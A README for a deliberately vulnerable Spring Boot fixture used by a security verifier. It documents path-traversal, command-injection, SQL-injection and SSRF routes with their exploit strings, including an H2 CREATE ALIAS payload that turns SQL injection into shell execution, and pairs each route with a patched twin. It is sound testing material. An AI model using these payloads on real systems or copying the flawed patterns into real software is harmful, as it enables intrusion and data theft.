# java-vulnapp

Deliberately vulnerable Spring Boot service: a fixture for the spector verifier. **Never deploy.**

- `src/main/java/com/example/vulnapp/VulnApplication.java`: the `@SpringBootApplication`
  class.
- `src/main/java/com/example/vulnapp/VulnController.java`: the single `@RestController` with
  every route.
- `src/main/resources/application.properties` sets `server.port=${PORT:8080}` and
  `server.address=${HOST:0.0.0.0}`. An in-memory H2 database (`jdbc:h2:mem:vulnapp`) is seeded
  from `schema.sql` and `data.sql` with `alice` and `bob`. The H2 console is off.
- `pom.xml` uses `spring-boot-starter-parent` 3.5.16, which pins every version (Spring 6.2.19,
  Tomcat 10.1.55, H2 2.3.232), and `java.version` 21.
- There is no Maven wrapper, so `mvn` must be on the PATH (Maven 3.6.3 or later).
- It was validated with Temurin 21.0.13.1 and Maven 3.9.16.
- Paths are relative to the start directory: it reads `public/`. Start it from the project
  root, not from `target/`.

Build and run:

```sh
mvn -B -DskipTests package          # -> target/java-vulnapp.jar (repackaged, ~25 MB)
cd /app && PORT=8080 java -jar target/java-vulnapp.jar      # HOST unset: binds 0.0.0.0
```

The first build downloads the dependencies into `~/.m2`, which took about 70 s on the
validation host. Startup takes about 3 s. The ready line is `Tomcat started on port 8080 (http) with context path '/'` (stdout).

## Routes

`$P` is the traversal prefix `../../../../../../`. A "nonce" is a fresh random marker for
each run.

| Route | Input (where) | Class | Exploit | Oracle (proof) | Safe twin |
|---|---|---|---|---|---|
| `GET /files` | `name` (query) to `Files.readString(Path.of("public").resolve(name))` | CWE-22 read | `name=$P` + `etc/passwd`, or a planted canary file. `name=/etc/passwd` works too, because `resolve` returns an absolute path unchanged. | the body is the outside file's content | `GET /safe/files` |
| `GET /ping` | `host` (query) to `Runtime.exec(new String[]{"sh", "-c", "echo pinging " + host})` | CWE-78 | `host=x; id` or `x; touch /tmp/<nonce>` | `uid=` in the body, or the file exists | `GET /safe/ping` |
| `GET /users` | `name` (query), concatenated into `JdbcTemplate.queryForList` | CWE-89 | `' OR '1'='1` / `' UNION SELECT secret FROM users--` | both users are returned, or `alice-secret` appears. A lone `'` gives a 500 `query failed: Syntax error in SQL statement ...` | `GET /safe/users` |
| `GET /fetch` | `url` (query) to `RestTemplate.getForObject` | CWE-918 | `url=http://<marker>/<nonce>` | the marker records the request, and the body is the marker's | `GET /safe/fetch` |

Safe twins are true negatives. Each one must come out `not-reproduced`:

| Safe route | Defence | Expected response to the exploit |
|---|---|---|
| `GET /safe/files?name=` | `root.resolve(name).normalize()` must `startsWith(root)` (and differ from it), where `root` is the absolute, normalized `public` | 403 `forbidden`. A legitimate `hello.txt` gives 200. |
| `GET /safe/ping?host=` | `new ProcessBuilder("echo", "pinging", host)`, no shell | 200. The payload is echoed literally and no `uid=` appears. |
| `GET /safe/users?name=` | `queryForList("... WHERE name = ?", String.class, name)` | 200, empty. `alice` gives `alice`. |
| `GET /safe/fetch?url=` | the scheme must be http(s), and `URI.getHost()` must be in {example.com, www.example.com}. It uses `java.net.http.HttpClient` with `Redirect.NEVER`, and each hop is checked. | 403 `host not allowed`. This includes `http://example.com@127.0.0.1/` and `file:///etc/passwd`. |

### Notes for oracles

- **CWE-78:** a safe twin echoes the payload back. A reflected payload proves nothing. The
  proof is an effect: the output of a command that ran (`uid=`), or a file it created.
- **CWE-89 reaches code execution:** H2 runs the whole string, so stacked statements work,
  and H2's `CREATE ALIAS` compiles Java. These two requests return `uid=` from `/users`:
  `name=x'; CREATE ALIAS SHX AS 'String shx(String c) throws Exception { return new String(new ProcessBuilder("sh","-c",c).start().getInputStream().readAllBytes()); }';--`,
  then `name=x' UNION SELECT SHX('id')--`. This was verified on a JDK. H2 compiles the alias
  source at run time, so on a JRE-only image this step probably fails. A CWE-78 finding on
  `/users` is real, not a false positive. `/safe/users` stays safe.
- **CWE-22:** `Files.readString` decodes UTF-8. A file that is not valid UTF-8 gives 404
  (MalformedInputException), even when the traversal itself worked. `/etc/passwd` is fine.
- **SSRF and `file://`:** RestTemplate refuses `file:` (502 `fetch failed: HttpURLConnection
  required for [file:/etc/passwd] ...`), so the proof needs an HTTP listener such as the
  marker.
- **Errors:** the routes catch their own exceptions and answer `text/plain;charset=UTF-8`. Any
  other failure is Spring Boot's JSON 500 (`{"timestamp":...,"status":500,...}`).
